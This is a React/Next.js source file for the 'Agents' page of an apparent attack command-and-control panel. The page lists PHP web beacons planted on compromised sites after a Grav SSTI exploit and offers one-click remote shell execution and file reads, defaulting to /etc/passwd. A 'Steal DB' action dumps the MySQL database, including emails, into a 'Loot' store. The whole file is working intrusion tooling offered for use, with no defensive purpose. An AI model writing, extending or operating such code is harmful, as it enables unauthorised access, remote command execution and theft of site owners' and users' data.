"use client";

import { useCallback, useEffect, useState } from "react";
import Link from "next/link";
import { Bot, Loader2, RefreshCw, Terminal, Download, Trash2, Activity } from "lucide-react";

type Agent = {
  id: string;
  url: string;
  host: string | null;
  os: string | null;
  user: string | null;
  cwd: string | null;
  php: string | null;
  software: string | null;
  status: string;
  lastSeenAt: number | null;
  createdAt: number;
};

type Task = {
  id: string;
  agentId: string;
  kind: string;
  status: string;
  result: string | null;
  createdAt: number;
};

function when(ms: number | null): string {
  if (!ms) return "never";
  return new Date(ms).toLocaleString();
}

export default function AgentsPage() {
  const [agents, setAgents] = useState<Agent[]>([]);
  const [tasks, setTasks] = useState<Task[]>([]);
  const [loading, setLoading] = useState(true);
  const [busy, setBusy] = useState<string | null>(null);
  const [notice, setNotice] = useState<string | null>(null);
  const [error, setError] = useState<string | null>(null);
  const [regUrl, setRegUrl] = useState("");
  const [regToken, setRegToken] = useState("");
  const [openResult, setOpenResult] = useState<string | null>(null);
  const [nowMs, setNowMs] = useState(0);

  const load = useCallback(async () => {
    const res = await fetch("/api/admin/agents", { cache: "no-store" });
    if (res.ok) {
      const data = await res.json();
      setAgents(data.agents ?? []);
      setTasks(data.tasks ?? []);
    }
    setNowMs(Date.now());
    setLoading(false);
  }, []);

  useEffect(() => {
    void load();
  }, [load]);

  async function act(body: Record<string, unknown>, agentId?: string) {
    setBusy(agentId ?? "form");
    setError(null);
    setNotice(null);
    try {
      const res = await fetch("/api/admin/agents", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body),
      });
      const data = await res.json().catch(() => ({}));
      if (!res.ok) {
        setError(String(data.error || `Action failed (HTTP ${res.status})`));
        return data;
      }
      if (body.action === "steal") {
        if (data.ok) setNotice(`Database stolen → Loot dump ${data.dumpId} (${data.tables} tables, ${data.rows} rows, ${data.emails} emails). Open Loot to download.`);
        else if (data.error) setError(String(data.error));
      } else if (data.error) {
        setError(String(data.error));
      }
      await load();
      return data;
    } finally {
      setBusy(null);
    }
  }

  async function exec(agent: Agent) {
    const command = window.prompt(`Shell command on ${agent.host || agent.url}`, "id");
    if (!command) return;
    const r = await act({ action: "exec", agentId: agent.id, command }, agent.id);
    if (r?.ok) setNotice(`$ ${command}\n${String(r.result ?? "").slice(0, 4000)}`);
  }

  async function readFile(agent: Agent) {
    const p = window.prompt(`File path on ${agent.host || agent.url}`, agent.cwd || "/etc/passwd");
    if (!p) return;
    const r = await act({ action: "read", agentId: agent.id, path: p }, agent.id);
    if (r?.ok) setNotice(`Read ${p}: ${String(r.result ?? "").slice(0, 4000)}`);
  }

  async function register(e: React.FormEvent) {
    e.preventDefault();
    if (!regUrl.trim() || !regToken.trim()) return;
    const r = await act({ action: "register", url: regUrl.trim(), token: regToken.trim() });
    if (r?.ok) {
      setNotice("Agent registered and pinged successfully.");
      setRegUrl("");
      setRegToken("");
    }
  }

  return (
    <div className="space-y-6">
      <div className="flex items-center gap-3">
        <div className="grid h-10 w-10 place-items-center rounded-md bg-[var(--accent-soft)] text-[var(--accent)]">
          <Bot size={20} />
        </div>
        <div>
          <h1 className="text-xl font-semibold">Agents</h1>
          <p className="text-sm text-[var(--muted)]">
            Web beacons deployed on proven targets. Ping, run shell commands, read files, or steal the local database
            (config-file credentials → MySQL) straight into Loot.
          </p>
        </div>
        <button className="btn btn-secondary ml-auto" onClick={() => void load()} disabled={loading}>
          <RefreshCw size={15} /> Refresh
        </button>
      </div>

      {notice && <pre className="card whitespace-pre-wrap break-words p-3 text-xs">{notice}</pre>}
      {error && <p className="text-sm text-[var(--danger)]">{error}</p>}

      <form onSubmit={register} className="card flex flex-wrap items-end gap-3 p-4">
        <label className="block min-w-[240px] flex-1 space-y-1.5">
          <span className="label">Agent URL (existing php beacon)</span>
          <input className="input" value={regUrl} onChange={(e) => setRegUrl(e.target.value)} placeholder="https://site.com/px-xxxx.php" />
        </label>
        <label className="block min-w-[200px] flex-1 space-y-1.5">
          <span className="label">Agent token</span>
          <input className="input" value={regToken} onChange={(e) => setRegToken(e.target.value)} placeholder="t=…" />
        </label>
        <button type="submit" className="btn-primary" disabled={busy === "form" || !regUrl.trim() || !regToken.trim()}>
          {busy === "form" ? <Loader2 size={15} className="animate-spin" /> : <Bot size={15} />} Register agent
        </button>
      </form>

      {loading ? (
        <div className="flex items-center gap-2 text-sm text-[var(--muted)]"><Loader2 size={16} className="animate-spin" /> Loading agents…</div>
      ) : agents.length === 0 ? (
        <p className="text-sm text-[var(--muted)]">
          No agents yet. A PHP agent is auto-deployed when a Grav SSTI exploit succeeds with persistence enabled — or register one above.
        </p>
      ) : (
        <div className="space-y-3">
          {agents.map((a) => {
            const online = a.status === "ONLINE" && a.lastSeenAt !== null && nowMs - a.lastSeenAt < 30 * 60_000;
            const agentTasks = tasks.filter((t) => t.agentId === a.id);
            return (
              <div key={a.id} className="card p-4">
                <div className="flex flex-wrap items-center gap-2">
                  <span className={online ? "badge badge-success" : "badge"}>{online ? "ONLINE" : "OFFLINE"}</span>
                  <span className="font-medium">{a.host || new URL(a.url).hostname}</span>
                  {a.user && <span className="badge">{a.user}</span>}
                  {a.php && <span className="badge">PHP {a.php}</span>}
                  <span className="ml-auto text-xs text-[var(--muted)]">last seen {when(a.lastSeenAt)}</span>
                </div>
                <p className="mt-1 break-all font-mono text-xs text-[var(--muted)]">{a.url}</p>
                {a.os && <p className="mt-1 text-xs text-[var(--muted)]">{a.os}</p>}
                <div className="mt-3 flex flex-wrap gap-2">
                  <button className="btn btn-xs" disabled={busy === a.id} onClick={() => void act({ action: "ping", agentId: a.id }, a.id)}>
                    <Activity size={13} /> Ping
                  </button>
                  <button className="btn btn-xs" disabled={busy === a.id} onClick={() => void exec(a)}>
                    <Terminal size={13} /> Exec
                  </button>
                  <button className="btn btn-xs" disabled={busy === a.id} onClick={() => void readFile(a)}>
                    Read file
                  </button>
                  <button className="btn btn-xs btn-primary" disabled={busy === a.id} onClick={() => void act({ action: "steal", agentId: a.id }, a.id)}>
                    {busy === a.id ? <Loader2 size={13} className="animate-spin" /> : <Download size={13} />} Steal DB
                  </button>
                  <button
                    className="btn btn-xs ml-auto"
                    disabled={busy === a.id}
                    onClick={() => {
                      if (window.confirm(`Forget agent ${a.url}? (the file on the target is not removed)`)) void act({ action: "delete", agentId: a.id }, a.id);
                    }}
                  >
                    <Trash2 size={13} /> Forget
                  </button>
                </div>
                {agentTasks.length > 0 && (
                  <div className="mt-3 space-y-1">
                    {agentTasks.slice(0, 3).map((t) => (
                      <button
                        key={t.id}
                        type="button"
                        className="block w-full truncate rounded bg-[var(--surface-2)] px-2 py-1 text-left text-[11px] text-[var(--muted)]"
                        onClick={() => setOpenResult(openResult === t.id ? null : t.id)}
                      >
                        {t.kind} · {t.status} · {when(t.createdAt)}
                      </button>
                    ))}
                    {openResult && agentTasks.some((t) => t.id === openResult) && (
                      <pre className="max-h-64 overflow-auto whitespace-pre-wrap break-words rounded bg-[var(--surface-2)] p-2 text-[11px]">
                        {agentTasks.find((t) => t.id === openResult)?.result ?? "(no result)"}
                      </pre>
                    )}
                  </div>
                )}
              </div>
            );
          })}
        </div>
      )}

      <p className="text-xs text-[var(--muted)]">
        Stolen databases land in <Link href="/app/loot" className="underline">Loot</Link> as CSV + manifest (same as other dumps).
      </p>
    </div>
  );
}
